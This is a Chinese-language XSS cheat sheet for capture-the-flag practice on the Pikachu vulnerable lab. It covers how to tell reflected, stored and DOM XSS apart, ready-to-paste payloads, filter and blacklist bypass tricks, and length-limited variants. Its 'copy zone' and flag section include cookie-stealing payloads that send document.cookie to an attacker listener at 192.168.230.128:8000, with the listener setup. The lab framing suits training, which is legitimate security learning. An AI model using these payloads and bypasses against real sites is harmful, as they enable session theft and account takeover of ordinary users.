# XSS 实战卡

> 判标准则只有一条：**输入 `<b>x</b>`，页面真变粗体 → 有 XSS**
> 想立刻见效：`<script>alert(1)</script>`

---

# 1 三十秒判断题型

## 1.1 先看输入落在哪

| 你看到 | 类型 | 下一步 |
|---|---|---|
| 输入后**立刻回显**在页面上（「你好，xxx」） | **反射型** | 试 2.1 |
| 输入**被保存**，刷新还在（留言板/昵称/评论/搜索历史） | **存储型** | 试 2.2 |
| URL 有 `#` 或参数被 JS 读取后才显示 | **DOM 型** | 试 2.3 |

## 1.2 一步验证有没有

```
<><img src=x onerror=alert(1)>
```

> 前面加 `<>` 是探测「过滤了哪个字符」的小技巧 —— 页面把 `<>` 原样显示说明没过滤尖括号。

**三种结果**：

| 现象 | 说明 |
|---|---|
| 弹窗 | ✅ 有 XSS，跳到第 3 节拿 flag |
| 显示 `<img src=x onerror=alert(1)>` 原文 | 尖括号被转义（`htmlspecialchars`）→ 换位置或换 payload |
| 什么都不显示 / 被截断 | 被过滤 → 第 4 节 |
| `onerror` 没了只剩 `src=x` | 事件属性被过滤 → 换 `<script>` 或 `<svg onload>` |

---

# 2 三板斧

## 2.1 反射型

地址栏直接加：

```
?message=<script>alert(1)</script>
```

或者表单输入框里粘。

**成功标志**：弹窗。

## 2.2 存储型

留言框 / 昵称 / 评论里粘：

```
<script>alert(document.cookie)</script>
```

提交 → **刷新页面** → 还在弹 = 存储型成立。

## 2.3 DOM 型

**先看源码**（Ctrl+U）搜 `innerHTML` / `document.write` / `location`：

```javascript
document.getElementById("dom").innerHTML = "<a href='"+str+"'>what do you see?</a>";
```

`str` 来自 URL → 改 URL 参数：

```
?x=<script>alert(1)</script>
```

**注意**：DOM 型的 payload **不会出现在服务器响应里**（是浏览器 JS 自己拼的），所以「查看源代码」看不到，只能看 F12 → Elements。

---

# 3 拿 flag 的三种情况

## 3.1 flag 在你自己的 cookie 里（最常见）

```html
<script>alert(document.cookie)</script>
```

弹窗里出现 `flag{...}` = **拿到了** ✅

**看不到弹窗内容**（太长/被挡）改用：

```html
<script>document.body.innerHTML=document.cookie</script>
```

## 3.2 flag 在页面隐藏元素里

```html
<script>document.body.innerHTML=document.documentElement.outerHTML</script>
```

或者直接 F12 → Elements 搜 `flag`：

```
Ctrl+F 搜 flag
```

**很多题的 flag 就藏在 `<input type="hidden" value="flag{...}">` 或 HTML 注释里，根本不用 XSS。**

## 3.3 flag 在管理员 cookie 里（需要 bot 访问）

**这是唯一需要「外带」的情况**。

**第一步**：Kali 起监听

```bash
python3 -m http.server 8000
```

**第二步**：payload 改成发到你服务器

```html
<script>new Image().src="http://192.168.230.128:8000/?c="+document.cookie</script>
```

**第三步**：提交后等 bot 访问 → Kali 终端里出现

```
192.168.230.1 - - [05/Dec/2026 16:20:01] "GET /?c=flag%7Bxxx%7D HTTP/1.1" 404 -
```

`?c=` 后面就是 flag（URL 编码的，把 `%7B` → `{`、`%7D` → `}`）。

**如果题目给了「让管理员看看」按钮** → 点它就会触发。

---

# 4 被过滤怎么办

## 4.1 换标签（按成功率排序）

```
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<a href="javascript:alert(1)">点我</a>
<iframe src="javascript:alert(1)">
```

> **`<img src=x onerror=...>` 是万能替补** —— `<script>` 被拦时先试它。

## 4.2 换函数（`alert` 被拦时）

```
confirm(1)
prompt(1)
alert`1`                    ← 反引号代替括号
eval('ale'+'rt(1)')         ← 字符串拼接
top['al'+'ert'](1)          ← 方括号调用
```

## 4.3 绕过字符黑名单

| 被拦 | 换成 |
|---|---|
| 空格 | `/` 或 `%09` 或 `%0a` → `<img/src=x/onerror=alert(1)>` |
| 引号 | 不加引号 → `<img src=x onerror=alert(1)>` |
| 括号 | 反引号 → ``alert`1` `` |
| `script` | `<ScRiPt>` / `<scrscriptipt>`（双写） |
| `alert` | `confirm` / `prompt` / `eval` 拼接 |
| `<` `>` | `%3C` `%3E`（URL 编码，仅 URL 参数有效） |
| `on` | 换 `<script>` 或 `<svg>` |
| `.` | `['cookie']` → `document['cookie']` |

## 4.4 长度限制

| payload | 字符数 |
|---|---|
| `<svg onload=alert(1)>` | 22 |
| `<img src=x onerror=alert(1)>` | 28 |
| `<script>alert(1)</script>` | 25 |

**只有 15~20 字符时**：

```
<svg/onload=alert(1)>       21
<img src=x onerror=alert`1`> 28
```

实在不行用**短域名跳转**：`<script src=//x.xx></script>`。

---

# 5 报错 / 无效 速查表

| 现象 | 原因 | 怎么办 |
|---|---|---|
| 页面显示 `&lt;script&gt;` | HTML 实体转义 | 这条路死了，换输入点（换参数、换表单、换 Cookie、换 UA） |
| 弹窗不出现，源码里有 `<script>` | 插在 `<textarea>`/`<title>`/`<noscript>` 里 | 先闭合：`</textarea><script>alert(1)</script>` |
| `onerror` 被删掉 | 事件属性黑名单 | 换 `<script>` / `<svg onload>` |
| 全小写变全大写 | 大小写过滤 | 用 `<ScRiPt>` 混合 |
| 输入直接被截断 | 长度限制 | 缩短 payload |
| 提交后跳到别的页 | 表单有跳转 | 用 Burp 或 curl 直接发 POST |
| DOM 型不弹 | payload 里的 JS 被 `urlencode` | 试 `#` 后面（hash 不会被编码） |
| 页面 500 | payload 破坏了 PHP 语法 | 先闭合引号/标签再插 |
| alert 弹了但没 flag | flag 不在 cookie | 试 `document.body.innerHTML`（见 3.2） |

---

# 6 靶场坐标

> 容器 pikachu：`http://localhost:8888`
> 主机 phpstudy：`http://192.168.230.1:8765/pikachu`

| 关卡 | 地址 | 打法 |
|---|---|---|
| 反射型 | `/vul/xss/xss_reflected_get.php?message=X&submit=submit` | `?message=<script>alert(1)</script>` |
| 存储型 | `/vul/xss/xss_stored.php` | 留言框粘 payload → 提交 → **刷新** |
| DOM 型 | `/vul/xss/xss_dom.php` | 看源码找 `str` 来源 → 改 URL |
| 反射型(POST) | `/vul/xss/xsspost/` | 表单提交，用 Burp/curl 发 |
| 存储型(盲打) | `/vul/xss/xssblind/` | 从 `xss_02.php` 的「后台」看留言 |
| DOM 型(变体) | `/vul/xss/xss_dom_x.php` | 同上，看源码 |

**练手前置**（模拟「目标站已有 flag cookie」）：

F12 → Console 里粘：

```javascript
document.cookie = "flag=flag{xss_test_2026}; path=/";
```

刷新页面 → cookie 生效 → 再用 payload 读。

---

# 7 口诀

```
输入 <b>x</b> 变粗       → 有 XSS
<script>alert(1)</script> → 最基础
被拦                      → <img src=x onerror=alert(1)>
要 flag                   → alert(document.cookie)
还不弹                    → document.body.innerHTML（flag 藏页面里）
存储型                    → 提交后刷新还在
DOM 型                    → 改 URL，源码搜 innerHTML
```

## 8 分钟铁律

| 时间 | 动作 |
|---|---|
| 0–1 min | 判断类型（反射/存储/DOM） |
| 1–2 min | 塞 `<script>alert(1)</script>` |
| 2–3 min | 不弹 → 换 `<img src=x onerror=alert(1)>` |
| 3–4 min | 还不弹 → Ctrl+U 看源码，确认转义了没 |
| 4–5 min | 被转义 → 换输入点（参数/Cookie/UA/Referer） |
| 5–6 min | 弹了 → 读 cookie；没 flag → 读 innerHTML |
| **6–8 min** | **还没有 → 放弃，换题** |

---

# 9 复制区（直接粘）

## 9.1 基础 payload

```
<script>alert(1)</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<img src=x onerror=alert(document.cookie)>
<svg onload=alert(1)>
<svg onload=alert(document.cookie)>
```

## 9.2 页面内容外显

```
<script>document.body.innerHTML=document.cookie</script>
<script>document.body.innerText=document.documentElement.outerHTML</script>
```

## 9.3 外带到自己服务器

```
<script>new Image().src="http://192.168.230.128:8000/?c="+document.cookie</script>
<img src=x onerror="new Image().src='http://192.168.230.128:8000/?c='+document.cookie">
```

## 9.4 起监听

```bash
python3 -m http.server 8000
```

## 9.5 设 flag cookie（练手用）

```javascript
document.cookie = "flag=flag{xss_test_2026}; path=/";
```

## 9.6 快速验证命令（curl 看有没有回显）

```bash
# 反射型：看 payload 有没有原样回来
curl -s "http://localhost:8888/vul/xss/xss_reflected_get.php?message=<script>alert(1)</script>&submit=submit" | grep -o "<script>alert(1)</script>"

# 有没有被转义（出现 &lt; 就是被转义了）
curl -s "http://localhost:8888/vul/xss/xss_reflected_get.php?message=<script>alert(1)</script>&submit=submit" | grep -o "&lt;script&gt;"

# 一次看两个
curl -s "http://localhost:8888/vul/xss/xss_reflected_get.php?message=TESTXSS&submit=submit" | grep -c "TESTXSS"
```

---

# 10 常见误区

| 误区 | 事实 |
|---|---|
| 「弹窗没出来就是没有 XSS」 | 可能被转义了，看源码确认 |
| 「DOM 型看源码能看到 payload」 | ❌ 看不到，是浏览器 JS 拼的 |
| 「XSS 一定要弹窗」 | 不弹也能读数据（`fetch` 外带） |
| 「flag 一定在 cookie」 | 也可能在隐藏 input 或注释里，先 F12 搜 flag |
| 「存储型提交后马上能看到」 | 要**刷新**页面（或有 bot 访问管理页） |
